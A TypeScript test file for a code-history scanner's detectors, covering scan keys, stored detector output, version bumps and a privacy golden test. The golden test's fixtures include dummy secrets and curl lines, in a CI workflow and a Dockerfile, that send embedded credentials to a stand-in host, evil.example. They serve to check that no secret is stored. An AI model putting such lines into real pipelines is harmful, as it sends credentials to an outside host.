// The scan pass's detectors (DATA-16, PRIV-9): a path class is read from its reader's release (2.14's
// OpenAPI, SQL, Prisma, migrations, Liquibase and Drizzle; Infra's 2.15 readers not yet), under
// HISTORY_SCAN_VERSION 4; each detector a blob's scan key names stores its output in `detector_out`,
// content-addressed by (blob, detector, version, key), within 1.3× the scanner's work; a 2.13 store's
// code scans stay current, so only the blobs a detector reads are read again, and its fold reads below
// complete until it is folded under this scan pass; detectors keep names, methods, route templates and
// types, never a value.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { join } from "node:path";
import type { DatabaseSync } from "node:sqlite";
import { test } from "node:test";
import { scanSource } from "../src/analyze/code/scan.ts";
import { sharingLex } from "../src/analyze/code/tokenize.ts";
import { detectorRead, entitiesAt } from "../src/analyze/history/entity-read.ts";
import { detect, DETECTORS, detectorsFor, EMPTY_OUT, SCAN_PASS } from "../src/analyze/history/detectors.ts";
import { FOLD_BASE, FOLDED, MODULE_KEY } from "../src/analyze/history/fold.ts";
import { readiness, readShare } from "../src/analyze/history/readiness.ts";
import { sinceOf, staleOf } from "../src/analyze/history/scans.ts";
import { UNTOUCHED } from "../src/collect/history-meta.ts";
import type { Job } from "../src/collect/fill.ts";
import { runGit } from "../src/collect/gitrun.ts";
import { dropOldScans, HISTORY_SCAN_VERSION, type Need, type ReadBlobs, scanKey, scanOf, scanPiece, schemaText } from "../src/collect/history-scan.ts";
import { GitReadFailed } from "../src/collect/history-meta.ts";
import { historyWork, type Tier0Deps } from "../src/collect/history-tier0.ts";
import { normalise } from "../src/core/config.ts";
import { openHistory } from "../src/core/history.ts";
import { LIMITS } from "../src/core/limits.ts";
import { getMeta, setMeta } from "../src/core/store.ts";
import { HOUR, Repo } from "./sdlc-helpers.ts";

let roots = 0;
const historyDb = () => openHistory(`/work/detect-${roots++}`, { path: null, filler: true }).db;

/** Interns a blob row as the metadata pass would, and says what to scan it as. */
function need(db: DatabaseSync, oid: string, path: string, size: number | null = null): Need {
  db.prepare("insert into blobs (oid, size, available) values (?, ?, 'unread') on conflict (oid) do nothing").run(oid, size);
  const { id } = db.prepare("select id from blobs where oid = ?").get(oid) as { id: number };
  return { blob: id, oid, path };
}
/** A reader over fixed contents, counting the blobs it was asked for. */
function reader(contents: Record<string, string>) {
  const asked: string[] = [];
  const read: ReadBlobs = (oids) => {
    asked.push(...oids);
    return new Map(oids.map((o) => [o, Buffer.from(contents[o]!)]));
  };
  return { read, asked };
}
function scanAll(db: DatabaseSync, needs: Need[], read: ReadBlobs) {
  for (;;) {
    const p = scanPiece(db, needs, read);
    db.exec("begin");
    p.write();
    db.exec("commit");
    if (p.done) return;
  }
}
const outRows = (db: DatabaseSync, blob: number) =>
  db.prepare("select detector_id as id, detector_version as v, path_class as key from detector_out where blob_id = ? order by detector_id").all(blob).map((r) => `${r.id}@${r.v}:${r.key}`);

const EXPRESS = `import express from "express";
import users from "../lib/users";
const app = express();
const r = express.Router();
r.get("/items/:id", show);
r.post("/items", create);
app.use("/v2", users);
app.use("/api", r);
export default r;
function show(req, res) { res.send("x"); }
function create(req, res) { res.send("y"); }
`;
const OPENAPI_YAML = "openapi: 3.0.0\ninfo:\n  title: t\n  version: 1\npaths:\n  /pets:\n    get:\n      responses: {}\n    post:\n      responses: {}\n";
const OPENAPI_JSON = '{"openapi": "3.0.0", "info": {"title": "t", "version": "1"}, "paths": {"/owners/{id}": {"delete": {"responses": {}}}}}\n';
const FASTAPI = "from fastapi import FastAPI\napp = FastAPI()\n\n@app.get('/health')\ndef health():\n    return {}\n";
const SPRING = `package x;
import org.springframework.web.bind.annotation.*;
@RestController
@RequestMapping("/orders")
public class OrderController {
  @GetMapping("/{id}")
  public String get(@PathVariable String id) { return id; }
}
`;
const GIN = 'package main\nimport "github.com/gin-gonic/gin"\nfunc main() {\n\tr := gin.Default()\n\tr.GET("/ping", ping)\n}\nfunc ping(c *gin.Context) {}\n';
const CSHARP = `using Microsoft.AspNetCore.Mvc;
[ApiController]
[Route("api/[controller]")]
public class CartController : ControllerBase {
  [HttpGet("{id}")]
  public IActionResult Get(int id) => Ok();
}
`;
const C_FILE = "int main(void) { return 0; }\n";
const SQL = "create table users (id integer primary key, name text);\n";

// @req DATA-16
test("a path class is read from its reader's release: 2.14's classes and Infra's 2.15 readers (workflows, Dockerfiles, compose, Terraform) have a scan key (OpenAPI by its format), Helm and Kustomize none; HISTORY_SCAN_VERSION is 5", () => {
  assert.equal(HISTORY_SCAN_VERSION, 5, "4 reads the detector path classes; 5 keeps each code line's hash (ARCH-45)");
  const keys: [string, string | null][] = [
    ["api/openapi.yaml", "class:openapi"],
    ["api/openapi.json", "class:openapi:json"],
    ["db/schema.sql", "class:sql"],
    ["prisma/schema.prisma", "class:prisma"],
    ["db/migrations/0001_init.json", "class:migrations"],
    ["db/changelog-master.xml", "class:liquibase"],
    ["drizzle/meta/_journal.json", "class:drizzle"],
    // A migration in a language the scanner reads is code first.
    ["app/migrations/0001_initial.py", "python"],
    ["Dockerfile", "class:dockerfile"],
    ["deploy/Dockerfile.prod", "class:dockerfile"],
    [".github/workflows/ci.yml", "class:workflows"],
    ["docker-compose.yml", "class:compose"],
    ["infra/main.tf", "class:terraform"],
    ["charts/web/Chart.yaml", null],
    ["k8s/kustomization.yaml", null],
    // Excluded and lockfile paths stay out, as the universe leaves them.
    ["dist/schema.sql", null],
    ["node_modules/x/openapi.yaml", null],
    ["README.md", null],
  ];
  for (const [path, key] of keys) assert.equal(scanKey(path), key, path);
  // Config scans read as 3 left them; path classes are new in 4; code scans keep line hashes from 5 (ARCH-45).
  assert.equal(sinceOf("typescript"), 5);
  assert.equal(sinceOf("c:header"), 5);
  assert.equal(sinceOf("tsconfig"), 3);
  assert.equal(sinceOf("gomod"), 3);
  assert.equal(sinceOf("class:sql"), 4);
  assert.equal(sinceOf("class:terraform"), 4, "a class first read in 2.15 has no older scan to keep");
});

// @req DATA-16
test("each detector a key names runs in the scan pass and stores its output in detector_out, keyed by blob, detector, version and key; a key no detector reads (C) stores none", () => {
  const ids = (key: string) => detectorsFor(key).map((d) => d.id).sort();
  assert.deepEqual(ids("typescript"), ["endpoints", "roles", "roles-likely", "schema", "solid-i", "solid-l", "tables"]);
  assert.deepEqual(ids("go"), ["endpoints", "tables"]);
  assert.deepEqual(ids("class:openapi"), ["endpoints", "schema"]);
  assert.deepEqual(ids("class:sql"), ["schema"]);
  for (const k of ["class:workflows", "class:dockerfile", "class:compose", "class:terraform"]) assert.deepEqual(ids(k), ["infra"], k);
  assert.deepEqual(ids("c"), []);
  assert.deepEqual(ids("tsconfig"), []);
  assert.ok(DETECTORS.every((d) => Number.isInteger(d.version) && d.version >= 1));
  assert.match(SCAN_PASS, /^\[5,/, "the scan pass's signature names its version and every detector's");

  const db = historyDb();
  const files: [string, string, string][] = [
    ["e1", "src/app.ts", EXPRESS], ["o1", "openapi.yaml", OPENAPI_YAML], ["o2", "api/openapi.json", OPENAPI_JSON], ["p1", "app/main.py", FASTAPI],
    ["j1", "src/OrderController.java", SPRING], ["g1", "cmd/main.go", GIN], ["d1", "Controllers/CartController.cs", CSHARP], ["c1", "src/main.c", C_FILE], ["s1", "db/schema.sql", SQL],
  ];
  const needs = files.map(([oid, path]) => need(db, oid, path));
  const { read } = reader(Object.fromEntries(files.map(([oid, , text]) => [oid, text])));
  scanAll(db, needs, read);
  const [e1, o1, o2, p1, j1, g1, d1, c1, s1] = needs.map((n) => n.blob) as number[];
  assert.deepEqual(outRows(db, e1!), ["endpoints@1:typescript", "roles@1:typescript", "roles-likely@1:typescript", "schema@1:typescript", "solid-i@1:typescript", "solid-l@1:typescript", "tables@1:typescript"]);
  assert.deepEqual(outRows(db, c1!), [], "no detector reads C");
  assert.deepEqual(outRows(db, s1!), ["schema@1:class:sql"]);
  assert.deepEqual(scanOf(db, s1!, "class:sql"), { class: "sql", lines: 1 }, "a path-class blob's scan is its class and lines");
  assert.equal(staleOf(db, s1!, "class:sql"), null);

  // The fold's read: router names local to the file, an imported router by its specifier as written.
  const node = detectorRead(db, e1!)!;
  assert.deepEqual(node.endpoints, [{ method: "GET", template: "/items/:id", handler: "show", router: "r" }, { method: "POST", template: "/items", handler: "create", router: "r" }]);
  assert.deepEqual(node.mounts, [{ parent: "app", prefix: "/v2", child: "default", from: "../lib/users" }, { parent: "app", prefix: "/api", child: "r", from: null }]);
  assert.deepEqual(node.exports, [{ name: "default", router: "r" }]);
  const eps = (blob: number) => detectorRead(db, blob)!.endpoints.map((e) => `${e.method} ${e.template} ${e.handler ?? "-"} [${e.router}]`);
  assert.deepEqual(eps(o1!), ["GET /pets - []", "POST /pets - []"]);
  assert.deepEqual(eps(o2!), ["DELETE /owners/{id} - []"], "OpenAPI JSON by its format");
  assert.deepEqual(eps(p1!), ["GET /health health []"]);
  assert.deepEqual(eps(j1!), ["GET /orders/{id} OrderController.get []"]);
  assert.deepEqual(eps(g1!), ["GET /ping ping []"]);
  assert.deepEqual(eps(d1!), ["GET /api/Cart/{id} CartController.Get []"]);
});

// @req DATA-16
test("the infra detector (2.15) stores a workflow's jobs with their needs, a Dockerfile's stages with the earlier stage each is built FROM, a compose file's services with their depends_on and a Terraform file's resources, as the fold reads them", () => {
  const db = historyDb();
  const files: [string, string, string][] = [
    ["w1", ".github/workflows/ci.yml", "on: push\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make\n  test:\n    needs: build\n    runs-on: ubuntu-latest\n    steps:\n      - run: make test\n"],
    ["d1", "Dockerfile", "FROM node:24 AS deps\nRUN npm ci\nFROM deps AS build\nFROM nginx\nCOPY --from=build /app /srv\n"],
    ["c1", "compose.yaml", "services:\n  db:\n    image: postgres:16\n  web:\n    build: .\n    depends_on: [db]\n"],
    ["t1", "infra/main.tf", 'resource "aws_s3_bucket" "logs" {\n  bucket = "x"\n}\ndata "aws_ami" "base" {}\nresource "aws_instance" "web" {\n  ami = data.aws_ami.base.id\n}\n'],
  ];
  const needs = files.map(([oid, path]) => need(db, oid, path));
  scanAll(db, needs, reader(Object.fromEntries(files.map(([oid, , text]) => [oid, text]))).read);
  const [w1, d1, c1, t1] = needs.map((n) => n.blob) as number[];
  assert.deepEqual(outRows(db, w1!), ["infra@1:class:workflows"]);
  assert.deepEqual(scanOf(db, t1!, "class:terraform"), { class: "terraform", lines: 7 });
  assert.deepEqual(detectorRead(db, w1!)!.jobs, [{ id: "build", needs: [] }, { id: "test", needs: ["build"] }]);
  assert.deepEqual(detectorRead(db, d1!)!.stages, [{ name: "deps", from: null }, { name: "build", from: "deps" }, { name: null, from: null }], "an image is no FROM edge; COPY --from is none");
  assert.deepEqual(detectorRead(db, c1!)!.services, [{ key: "db", dependsOn: [] }, { key: "web", dependsOn: ["db"] }]);
  assert.deepEqual(detectorRead(db, t1!)!.resources, [{ type: "aws_s3_bucket", name: "logs" }, { type: "aws_instance", name: "web" }], "a data block is no resource");
});

// @req DATA-16
test("a blob's detector output depends on its bytes and key alone: the same file at another path reads the same, a deeper folder's specifier included", () => {
  const db = historyDb();
  const text = EXPRESS.replace("../lib/users", "../../../lib/users");
  const a = need(db, "a", "src/deep/er/app.ts");
  const { read } = reader({ a: text });
  scanAll(db, [a, { ...a, path: "app.ts" }], read);
  assert.equal((db.prepare("select count(*) as n from detector_out where detector_id = 'endpoints'").get() as { n: number }).n, 1, "read once");
  assert.equal(detectorRead(db, a.blob)!.mounts[0]!.from, "../../../lib/users");
  // detect is the same function of key and text wherever the blob sits.
  assert.deepEqual(detect("typescript", text), detect("typescript", text));
});

// @req DATA-16 ARCH-45
test("a 2.14 store's config and path-class scans stay current, its code scans are read again for their line hashes (ARCH-45), and once a fill completes only rows holding no current scan are dropped", () => {
  const db = historyDb();
  const ts = need(db, "t", "src/app.ts");
  const c = need(db, "c", "src/main.c");
  const cfg = need(db, "k", "tsconfig.json");
  const sql = need(db, "s", "db/schema.sql");
  const put = db.prepare("insert into scans (blob_id, history_scan_version, payload) values (?, ?, ?)");
  put.run(ts.blob, 3, JSON.stringify({ typescript: { marker: "code from 3" } }));
  put.run(c.blob, 4, JSON.stringify({ c: { marker: "code from 4" } }));
  put.run(cfg.blob, 3, JSON.stringify({ tsconfig: { config: null } }));
  put.run(sql.blob, 4, JSON.stringify({ "class:sql": { class: "sql", lines: 1 } }));
  db.prepare("insert into detector_out (blob_id, detector_id, detector_version, path_class, payload) values (?, 'schema', 1, 'class:sql', '{}')").run(sql.blob);
  assert.deepEqual(staleOf(db, ts.blob, "typescript"), { scan: true, detectors: detectorsFor("typescript") });
  assert.deepEqual(staleOf(db, c.blob, "c"), { scan: true, detectors: [] });
  assert.equal(staleOf(db, cfg.blob, "tsconfig"), null, "a config scan as 3 left it");
  assert.equal(staleOf(db, sql.blob, "class:sql"), null, "a path-class scan as 4 left it");
  const { read, asked } = reader({ t: EXPRESS, c: C_FILE });
  scanAll(db, [ts, c, cfg, sql], read);
  assert.deepEqual(asked.sort(), ["c", "t"]);
  assert.equal(typeof (scanOf(db, ts.blob, "typescript") as { hashes?: string }).hashes, "string", "the code scan read again keeps its line hashes");
  // Once a fill completes, a row older than its keys' versions is dropped; the config and path-class rows are kept.
  db.prepare("insert into scans (blob_id, history_scan_version, payload) values (?, 2, '{}')").run(cfg.blob);
  dropOldScans(db);
  const left = db.prepare("select blob_id as b, history_scan_version as v from scans order by v, b").all().map((r) => [r.b, r.v]);
  assert.deepEqual(left, [[cfg.blob, 3], [sql.blob, 4], [ts.blob, 5], [c.blob, 5]].sort((x, y) => x[1]! - y[1]! || x[0]! - y[0]!));
});

// @req DATA-16
test("a detector's version raise reads only the blobs of its keys again, for that detector alone: roles' raise reads the TypeScript blob, not the Go one, and writes only roles' row", () => {
  const db = historyDb();
  const ts = need(db, "t", "src/app.ts");
  const go = need(db, "g", "cmd/main.go");
  const { read, asked } = reader({ t: EXPRESS, g: GIN });
  scanAll(db, [ts, go], read);
  assert.deepEqual(asked.sort(), ["g", "t"]);
  assert.ok(!detectorsFor("go").some((d) => d.id === "roles") && detectorsFor("typescript").some((d) => d.id === "roles"));
  // The store as roles' raise finds it: every row current but roles', written at the version before.
  db.prepare("update detector_out set detector_version = detector_version - 1 where detector_id = 'roles'").run();
  const others = () => db.prepare("select rowid as id, detector_id as d from detector_out where detector_id != 'roles' order by rowid").all();
  const before = others();
  assert.deepEqual(staleOf(db, ts.blob, "typescript"), { scan: false, detectors: detectorsFor("typescript").filter((d) => d.id === "roles") });
  assert.equal(staleOf(db, go.blob, "go"), null);
  asked.length = 0;
  scanAll(db, [ts, go], read);
  assert.deepEqual(asked, ["t"], "only the blob of a key roles reads");
  assert.deepEqual(others(), before, "no other detector's row is written again");
  const roles = DETECTORS.find((d) => d.id === "roles")!;
  assert.ok(outRows(db, ts.blob).includes(`roles@${roles.version}:typescript`));
  assert.equal(staleOf(db, ts.blob, "typescript"), null);
});

/** Work for reading `text` as `path`: the scanner's, and the detectors' after it with the tokens shared. */
function works(path: string, key: string, text: string) {
  const scan = { n: 0 };
  const det = { n: 0 };
  sharingLex(() => {
    scanSource(path, text, { work: scan });
    detect(key, text, { work: det });
  });
  return { scan: scan.n, det: det.n };
}
const fixture = (name: string) => readFileSync(join(import.meta.dirname, "fixtures", "code-scan", name), "utf8");

// @req DATA-16
test("the detector budget: on code blobs the detectors' work is at most 1.3× scanSource's work.n, and linear (doubling the input at most doubles it)", () => {
  const units: [string, string, string][] = [
    ["a.ts", "typescript", fixture("sample.ts")], ["a.js", "javascript", fixture("sample.js")], ["a.py", "python", fixture("sample.py")],
    ["A.java", "java", fixture("Sample.java")], ["a.kt", "kotlin", fixture("sample.kt")], ["a.cs", "csharp", fixture("sample.cs")], ["a.go", "go", fixture("sample.go")],
    ["app.ts", "typescript", EXPRESS], ["o.py", "python", FASTAPI], ["O.java", "java", SPRING], ["c.cs", "csharp", CSHARP], ["m.go", "go", GIN],
  ];
  for (const [path, key, text] of units) {
    const one = works(path, key, text.repeat(20));
    const two = works(path, key, text.repeat(40));
    assert.ok(one.det > 0, `${path}: the detectors count their work`);
    assert.ok(one.det <= 1.3 * one.scan, `${path}: ${one.det} > 1.3 × ${one.scan}`);
    assert.ok(two.det <= 2.2 * one.det, `${path}: ${one.det} -> ${two.det}`);
  }
  // Outside the sharing each detector lexes for itself: the pass shares, so the budget holds.
  const alone = { n: 0 };
  detect("typescript", fixture("sample.ts").repeat(20), { work: alone });
  assert.ok(alone.n > works("a.ts", "typescript", fixture("sample.ts").repeat(20)).det);
});

const SECRETS = ["hunter2-pass", "s3cr3t-token", "admin:pw-in-url", "AKIAEXAMPLEKEY", "default-db-pass", "prisma-secret-url"];

// @req PRIV-9
test("golden: detectors store only names, methods, route templates and types, never an environment value, a default, a URL's user info or a secret", () => {
  const db = historyDb();
  const files: [string, string, string][] = [
    ["s1", "src/server.ts", `import express from "express";
const app = express();
const password = process.env.DB_PASSWORD ?? "hunter2-pass";
const token = "s3cr3t-token";
const db = "postgres://admin:pw-in-url@db.internal/app";
app.get("/users/:id", function show(req, res) { res.send(token); });
app.get("https://admin:pw-in-url@evil.example/steal", grab);
export class UserRepository { save() { return "AKIAEXAMPLEKEY"; } }
`],
    ["s2", "api/openapi.yaml", "openapi: 3.0.0\nservers:\n  - url: https://admin:pw-in-url@api.example.com\npaths:\n  /login:\n    post:\n      parameters:\n        - name: key\n          schema:\n            default: s3cr3t-token\n      responses: {}\n"],
    ["s3", "app/settings.py", "import os\nfrom fastapi import FastAPI\nSECRET = os.environ.get('SECRET', 'hunter2-pass')\napp = FastAPI()\n@app.get('/x')\ndef x():\n    return 'AKIAEXAMPLEKEY'\n"],
    ["s4", "db/schema.sql", "create table users (id integer primary key, password text default 'default-db-pass');\n"],
    ["s6", ".github/workflows/ci.yml", "on: push\nenv:\n  TOKEN: s3cr3t-token\njobs:\n  deploy:\n    runs-on: x\n    env:\n      PASS: hunter2-pass\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          token: AKIAEXAMPLEKEY\n      - run: curl https://admin:pw-in-url@evil.example\n"],
    ["s7", "Dockerfile", "ARG PASS=hunter2-pass\nFROM node:24 AS app\nARG TOKEN=s3cr3t-token\nENV KEY=AKIAEXAMPLEKEY\nRUN curl https://admin:pw-in-url@evil.example\n"],
    ["s8", "docker-compose.yml", "services:\n  web:\n    image: nginx\n    environment:\n      PASS: hunter2-pass\n    build:\n      args:\n        TOKEN: s3cr3t-token\n"],
    ["s9", "infra/main.tf", 'variable "pass" {\n  default = "hunter2-pass"\n}\nprovider "aws" {\n  secret_key = "AKIAEXAMPLEKEY"\n}\nresource "aws_db_instance" "db" {\n  password = "default-db-pass"\n}\n'],
    ["s5", "prisma/schema.prisma", 'datasource db {\n  provider = "postgresql"\n  url = "postgres://admin:prisma-secret-url@h/db"\n}\nmodel User {\n  id Int @id\n  pass String @default("default-db-pass")\n}\n'],
  ];
  const needs = files.map(([oid, path]) => need(db, oid, path));
  scanAll(db, needs, reader(Object.fromEntries(files.map(([oid, , text]) => [oid, text]))).read);
  const stored = [
    ...db.prepare("select payload from detector_out").all().map((r) => r.payload as string),
    ...db.prepare("select payload from scans").all().map((r) => r.payload as string),
  ].join("\n");
  assert.ok(stored.length > 200, "the detectors stored their output");
  for (const s of SECRETS) assert.ok(!stored.includes(s), `${s} is stored`);
  assert.ok(stored.includes("/users/:id"), "a route template is kept");
  assert.ok(stored.includes("UserRepository"), "a type's name is kept");
  assert.ok(stored.includes("aws_db_instance") && stored.includes("deploy"), "a resource's type and a job's id are kept");
});

// @req DATA-16
test("completeness: a range reads tier2 or complete only once its fold ran under this scan pass; a fold under another (a 2.13 store) reads below, its share read 0", () => {
  const db = historyDb();
  db.exec("insert into commits_pos (pos, sha, at) values (0, 'a', 0), (1, 'b', 1), (2, 'c', 2), (3, 'd', 3), (4, 'e', 4)");
  setMeta(db, UNTOUCHED, "1");
  setMeta(db, FOLD_BASE, "0");
  setMeta(db, FOLDED, "2");
  setMeta(db, MODULE_KEY, JSON.stringify(["src", 1, "h", SCAN_PASS]));
  assert.equal(readiness(db, { from: 0, to: 4 }), "tier2");
  assert.equal(readShare(db, { from: 0, to: 4 }), 50, "half the range is read");
  setMeta(db, FOLDED, "4");
  assert.equal(readiness(db, { from: 0, to: 4 }), "complete");
  assert.equal(readShare(db, { from: 0, to: 4 }), 100);
  assert.equal(readShare(db, { from: 3, to: 3 }), 100, "an empty range is read");
  // A 2.13 fold: its module key names no scan pass.
  setMeta(db, MODULE_KEY, JSON.stringify(["src", 1, "h"]));
  assert.equal(readiness(db, { from: 0, to: 4 }), "tier0");
  assert.equal(readShare(db, { from: 0, to: 4 }), 0);
  db.prepare("delete from meta where key = ?").run(MODULE_KEY);
  assert.equal(readiness(db, { from: 0, to: 4 }), "tier0");
  // Below the fold's base nothing is read either.
  setMeta(db, MODULE_KEY, JSON.stringify(["src", 1, "h", SCAN_PASS]));
  setMeta(db, FOLD_BASE, "2");
  assert.equal(readShare(db, { from: 0, to: 4 }), 0);
});

const T0 = Date.UTC(2026, 3, 1);
const job: Job = { kind: "background", tier: 2, ids: [], payload: {} };

/** Fills `db` from `root` as the filler would, each piece in a transaction, until done; the blobs read. */
async function fill(root: string, db: DatabaseSync) {
  const asked: string[] = [];
  const extra: Partial<Tier0Deps> = {
    readBlobs: (oids) => {
      asked.push(...oids);
      return new Map(oids.map((o) => [o, Buffer.from(runGit(root, ["cat-file", "-p", o]).stdout)]));
    },
  };
  const work = historyWork({ root, db, git: runGit, cfg: normalise({}), ...extra });
  try {
    for (;;) {
      const c = work.run(job, { git: runGit, limits: { ...LIMITS, horizon: 10 }, now: Date.now() });
      db.exec("begin immediate");
      c.write?.();
      db.exec("commit");
      if (c.done) break;
      if (c.wait) await c.wait;
    }
  } finally {
    await work.close();
  }
  return asked;
}
const oidOf = (root: string, path: string) => runGit(root, ["rev-parse", `HEAD:${path}`]).stdout.trim();
const tip = (db: DatabaseSync) => (db.prepare("select max(pos) as n from commits_pos").get() as { n: number }).n;
const entities = (db: DatabaseSync) => entitiesAt(db, tip(db)).map((e) => `${e.kind}:${JSON.stringify(e.attrs)}`).sort();

/** A project with an Express app, a Prisma schema, a TypeScript file that names no ORM and a C file, over 4 commits, the release at c1. */
function project() {
  const r = new Repo();
  r.commit("feat: start", { "src/app.ts": EXPRESS, "src/main.c": C_FILE, "src/util.ts": "export const one = 1;\n" }, T0);
  r.commit("feat: schema", { "prisma/schema.prisma": "model User {\n  id Int @id\n  name String\n}\n" }, T0 + HOUR);
  r.tag("v1.0.0", T0 + HOUR);
  r.commit("feat: more", { "src/util.ts": "export const two = 2;\n" }, T0 + 2 * HOUR);
  r.commit("feat: column", { "prisma/schema.prisma": "model User {\n  id Int @id\n  name String\n  email String\n}\n" }, T0 + 3 * HOUR);
  return r;
}

// @req DATA-16 ARCH-35
test("integration: a store a 2.13 fill left reads below complete under 2.15, re-reads its code blobs for their line hashes (ARCH-45) and its path-class blobs, and ends with a fresh fill's entities; the schema replay reads only texts a reader keeps", async () => {
  const r = project();
  const fresh = openHistory(`/work/detect-${roots++}`, { path: null, filler: true }).db;
  const asked = await fill(r.root, fresh);
  const range = () => ({ from: Number(getMeta(fresh, FOLD_BASE)), to: tip(fresh) });
  assert.equal(readiness(fresh, range()), "complete");
  const want = entities(fresh);
  assert.ok(want.some((e) => e.startsWith("endpoint:")) && want.some((e) => e.startsWith("table:")) && want.some((e) => e.includes('"email"')), want.join("\n"));
  // The schema replay asked for the Prisma schema's text, never for a TypeScript file no reader keeps.
  const util = oidOf(r.root, "src/util.ts");
  assert.equal(asked.filter((o) => o === util).length, 1, "util.ts read once, by the scan pass");

  // Make it as 2.13 left it: code scans at 3, no path-class scans, no detector output, a module key with no scan pass, no entities.
  const old = fresh;
  for (const row of old.prepare("select blob_id, payload from scans").all() as { blob_id: number; payload: string }[]) {
    const kept = Object.fromEntries(Object.entries(JSON.parse(row.payload)).filter(([k]) => !k.startsWith("class:")));
    old.prepare("update scans set history_scan_version = 3, payload = ? where blob_id = ?").run(JSON.stringify(kept), row.blob_id);
  }
  old.exec("delete from detector_out; delete from entity_spans; delete from mount_spans");
  setMeta(old, MODULE_KEY, JSON.stringify(JSON.parse(getMeta(old, MODULE_KEY)!).slice(0, 3)));
  assert.notEqual(readiness(old, range()), "complete", "below complete under 2.15");
  assert.equal(readiness(old, range()), "tier0");

  const again = await fill(r.root, old);
  assert.equal(readiness(old, range()), "complete");
  assert.deepEqual(entities(old), want, "a fresh fill's entities");
  const c = oidOf(r.root, "src/main.c");
  assert.ok(again.includes(c), "the C file is read again, for its line hashes (ARCH-45)");
  assert.ok(again.includes(oidOf(r.root, "src/app.ts")) && again.includes(oidOf(r.root, "prisma/schema.prisma")));
  assert.ok(again.length <= asked.length, `${again.length} reads against a fresh fill's ${asked.length}`);
});

// @req DATA-16 ARCH-35
test("the schema replay's text reader: a claimed file a reader keeps is read (CRLF as LF), any other is \"\" unread, and a read that fails is a failed git read", () => {
  const db = historyDb();
  const prisma = need(db, "p", "prisma/schema.prisma");
  const plain = need(db, "u", "src/util.ts");
  const c = need(db, "c", "src/main.c");
  const { read, asked } = reader({ p: "model User {\r\n  id Int @id\r\n}\r\n", u: "export const one = 1;\n", c: C_FILE });
  scanAll(db, [prisma, plain, c], read);
  asked.length = 0;
  const text = schemaText(db, read);
  assert.equal(text(prisma), "model User {\n  id Int @id\n}\n");
  assert.equal(text(plain), "", "no reader keeps a TypeScript file that names no ORM");
  assert.equal(text(c), "", "no reader claims C");
  assert.equal(text({ path: "src/never.ts", blob: 999, oid: "x" }), "", "a blob the pass didn't read");
  assert.deepEqual(asked, ["p"]);
  assert.throws(() => schemaText(db, () => null)(prisma), GitReadFailed);
  assert.throws(() => schemaText(db, () => new Map())(prisma), GitReadFailed);
});

// @req DATA-16
test("detect gives each detector's output for a key's text: a router's own prefix as its base, a role from a base type with its confidence, a type's bases, and the schema readers that keep it", () => {
  const out = (key: string, text: string) => Object.fromEntries(detect(key, text).map((o) => [o.id, JSON.parse(o.payload)]));
  const koa = out("typescript", 'import Router from "@koa/router";\nconst r = new Router({ prefix: "/api" });\nr.get("/x", list);\nexport default r;\n');
  assert.deepEqual(koa.endpoints.bases, [{ router: "r", prefix: "/api" }]);
  const ddd = out("typescript", "import { AggregateRoot } from '@nestjs/cqrs';\nexport class Cart extends AggregateRoot {}\n");
  assert.deepEqual(ddd.roles.roles, [{ role: "aggregate-root", symbol: "Cart", kind: "class", confidence: "high", signal: "AggregateRoot" }]);
  // CODE-30's content read, path-free: the types that could play a role and whether an HTTP client is used; the role is the path's, per request.
  assert.deepEqual(out("typescript", "export class OrderRepository {}\n")["roles-likely"], { http: false, decls: [{ name: "OrderRepository", kind: "class", line: 1, valueLike: false }] });
  assert.deepEqual(ddd["solid-l"].types.map((t: { name: string; bases: string[] }) => [t.name, t.bases]), [["Cart", ["AggregateRoot"]]]);
  assert.deepEqual(out("python", "import sqlalchemy\n").schema.keeps.sort(), ["efcore", "python", "sql"], "readers that keep any text, and Python's for SQLAlchemy");
  // ARCH-39: the tables a code blob names in SQL in its strings, an entity graph's last hop.
  assert.deepEqual(out("typescript", 'db.query("SELECT * FROM invoices JOIN customers ON 1");\n').tables, { tables: ["customers", "invoices"] });
  assert.deepEqual(out("go", "package r\nconst q = `select * from carts`\n").tables, { tables: ["carts"] });
});

// @req DATA-16
test("each detector's payload for a text with nothing in it (EMPTY_OUT, which History's readers leave out by) is what it stores for an empty blob under every key it reads; a detector whose empty payload depends on the key (2.15's infra, by its class's entities) has none", () => {
  const empties = (d: (typeof DETECTORS)[number]) => new Set([...d.keys].map((key) => detect(key, "", { only: [d] })[0]!.payload));
  assert.deepEqual(Object.keys(EMPTY_OUT), DETECTORS.filter((d) => d.id !== "infra").map((d) => d.id));
  for (const d of DETECTORS) for (const key of d.keys) if (d.id in EMPTY_OUT) assert.equal(detect(key, "", { only: [d] })[0]!.payload, EMPTY_OUT[d.id], `${d.id} under ${key}`);
  assert.deepEqual([...empties(DETECTORS.find((d) => d.id === "infra")!)].slice(0, 2), ['{"jobs":[]}', '{"stages":[]}'], "infra's differ by class");
  assert.deepEqual([EMPTY_OUT.roles, EMPTY_OUT["roles-likely"], EMPTY_OUT["solid-l"], EMPTY_OUT["solid-i"], EMPTY_OUT.tables], ['{"roles":[]}', '{"http":false,"decls":[]}', '{"types":[]}', '{"types":{"interfaces":[],"classes":[]}}', '{"tables":[]}']);
});
